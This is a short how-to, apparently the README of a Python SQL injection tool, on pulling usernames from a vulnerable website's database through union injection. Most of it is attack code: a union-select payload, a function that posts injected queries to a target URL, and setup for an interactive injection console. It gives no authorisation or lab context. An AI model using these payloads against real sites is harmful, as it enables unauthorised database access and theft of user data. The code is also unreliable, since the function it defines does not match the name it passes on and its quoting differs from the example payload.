# How to do an SQL injection

First of all you need to find out the type of injection you need

## Union Injection
> You need an injection function
> An injection function is function that takes an SQL expression as input and returns a string
>
> ### Example
> We need to print all the username in a table of users in a website that is vulnerable to a simple union injection
> The website gives us a result('lol') if we send a string like "' union select 'lol'"
> In this case the input to the injection function will be something like
> ```sql
> (select username from users limit 1 offset 0)
> ```
> Now we need to build our injection function
> ```python
> def injection(expr):
>     query=f'" union select {expr}'
>     response=post(URL,query)
>     return response
>```
>
> post can be anything that sends our query to the server and returns its response
> We need to return the result of our query, in our case response
> 
> Now we need to build our SQLInjector object, in this case we use an UnionInjector object
> ```python
> inject = UnionInjector(union_injection, database_type=MySQL())
> ```
> 
> This object contains all the code we need to have a nice console to use to perform our injection
> You need to know the database type, in our example we use MySQL
>
> Now to use the object and have our console we use its main method
> ```python
> inject.main()
> ```
>
>